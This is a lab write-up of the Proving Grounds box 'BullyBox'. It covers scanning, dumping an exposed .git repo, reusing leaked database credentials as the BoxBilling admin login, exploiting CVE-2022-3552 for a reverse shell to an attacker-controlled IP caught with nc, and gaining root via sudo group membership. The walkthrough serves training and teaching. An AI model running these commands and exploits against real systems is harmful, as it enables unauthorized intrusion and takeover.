---
title: "BullyBox - Writeup"
linkTitle: "BullyBox"
weight: 7
featured: true
platform: "PG"
name: "BullyBox"
os: "Linux"
difficulty: "Medium"
release: "N/A"
ip: "192.168.242.27"
# Drop a real avatar at static/img/pg/bullybox.png and uncomment:
# avatar: "/img/pg/bullybox.png"
tags: ["linux", "boxbilling", "git-dumper", "exposed-git-repo", "cve-2022-3552", "authenticated-file-upload", "sudo-group"]
description: "Medium Linux box running BoxBilling behind a virtual host. An exposed .git directory leaks the application's database credentials, which double as valid BoxBilling admin creds for CVE-2022-3552, an authenticated file upload RCE."
---

{{< htb name="BullyBox" os="Linux" difficulty="Medium" ip="192.168.242.27" platform="PG" >}}

## Reconnaissance

```
(root㉿kali)# rustscan -a 192.168.242.27
```
```
Open 192.168.242.27:22
Open 192.168.242.27:80
```

```
(root㉿kali)# nmap 192.168.242.27 -p22,80 --script http* -sCV
```
```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.1
80/tcp open  http    Apache httpd 2.4.52 (Ubuntu)
|_http-title: Site doesn't have a title (text/html).
```

Browsing straight to the IP fails, the server expects a specific Host header and redirects to a virtual host name.

![Firefox unable to resolve bullybox.local before it's added to /etc/hosts](/img/pg/bullybox/01-dns-resolution-failure.png)

```
(root㉿kali)# echo "192.168.242.27  bullybox.local" >> /etc/hosts
```

With the host entry in place, the site resolves normally and serves a standard BoxBilling client portal.

![BoxBilling client-facing sign-in page after resolving bullybox.local](/img/pg/bullybox/02-boxbilling-login-page.png)

## Enumeration

```
(root㉿kali)# ffuf -u "http://bullybox.local/FUZZ" -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt -c -fs 3971
```
```
.git/config             [Status: 200, Size: 92, Words: 9, Lines: 6, Duration: 108ms]
.git/HEAD               [Status: 200, Size: 23, Words: 2, Lines: 2, Duration: 108ms]
.git/index              [Status: 200, Size: 495864, Words: 1537, Lines: 1362, Duration: 106ms]
```

An exposed `.git` directory, the entire repository history is reconstructible from here.

```
(root㉿kali)# git-dumper http://bullybox.local/.git/ bully
(root㉿kali)# cd bully && ls
```
```
bb-config.php  bb-data  bb-ipn.php  bb-load.php  bb-modules  index.php  rb.php  robots.txt  LICENSE
```

The `bb-*` file naming matches **BoxBilling**, an open-source billing/client management platform. Its own config file is sitting right in the dumped repo.

```
(root㉿kali)# cat bb-config.php
```
```
'db' =>
  array (
    'type' => 'mysql',
    'host' => 'localhost',
    'name' => 'boxbilling',
    'user' => 'admin',
    'password' => 'Playing-Unstylish7-Provided',
  ),
```

The database credentials are in hand. Since BoxBilling's own admin account commonly reuses database-adjacent passwords in this kind of setup, worth testing directly against the staff login before anything else.

```
(root㉿kali)# ffuf -u "http://bullybox.local/FUZZ" -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-directories.txt -c -e .php,.html,.js -fs 3971
```
```
bb-admin.php            [Status: 200, Size: 4029, Words: 1593, Lines: 4, Duration: 93ms]
bb-admin                [Status: 302, Size: 0, Words: 1, Lines: 1, Duration: 99ms]
```

`/bb-admin` redirects to BoxBilling's staff login panel.

![BoxBilling staff login form with admin@bullybox.local and the leaked password entered](/img/pg/bullybox/03-boxbilling-admin-login.png)

The leaked credentials, `admin@bullybox.local` : `Playing-Unstylish7-Provided`, log straight in.

![BoxBilling admin dashboard after authenticating](/img/pg/bullybox/04-boxbilling-admin-dashboard.png)

## Initial Foothold

BoxBilling versions up to 4.22.1.5 are affected by **CVE-2022-3552**, an authenticated unrestricted file upload vulnerability that lets an admin account upload arbitrary files, including executable PHP, through the file manager.

```
(root㉿kali)# git clone https://github.com/0xk4b1r/CVE-2022-3552
```

Set the callback host and port in the exploit before running it.

```python
$ip = '192.168.45.249';  // You have changed this
$port = 4411;             // And this
```

```
(root㉿kali)# python CVE-2022-3552.py -d http://bullybox.local -u 'admin@bullybox.local' -p 'Playing-Unstylish7-Provided'
```

```
(root㉿kali)# nc -lnvp 4411
```
```
connect to [192.168.45.249] from (UNKNOWN) [192.168.242.27] 53238
uid=1001(yuki) gid=1001(yuki) groups=1001(yuki),27(sudo)
```

The uploaded payload executes as `yuki`, who is already a member of the **sudo** group.

## Privilege Escalation

```
$ python3 -c 'import pty; pty.spawn("/bin/bash")'
yuki@bullybox:/home/yuki$ sudo -i
```
```
root@bullybox:~# cat /root/proof.txt
c954ea094fba5e08d3244c9d4551a15a
```

`yuki`'s own group membership in `sudo` is enough, no password or specific rule needed, `sudo -i` drops straight into a root shell.

## Lessons learned

- A redirect to an unresolvable hostname is a cue to add it to `/etc/hosts` immediately, not a dead end. Many apps refuse to serve content without a matching Host header.
- An exposed `.git` directory is effectively a full source code and history leak. `git-dumper` reconstructs the entire working tree, including config files that were later removed from the live site but never purged from git history.
- Database credentials found in a leaked config file are worth testing against the application's own admin login too, infrastructure credentials and app credentials are frequently shared or reused on smaller deployments.
- A low-privilege user who already belongs to the `sudo` group doesn't need an exploit, `sudo -i` alone is root. Checking `groups` right after landing a shell is worth doing before hunting for a more complex privesc path.
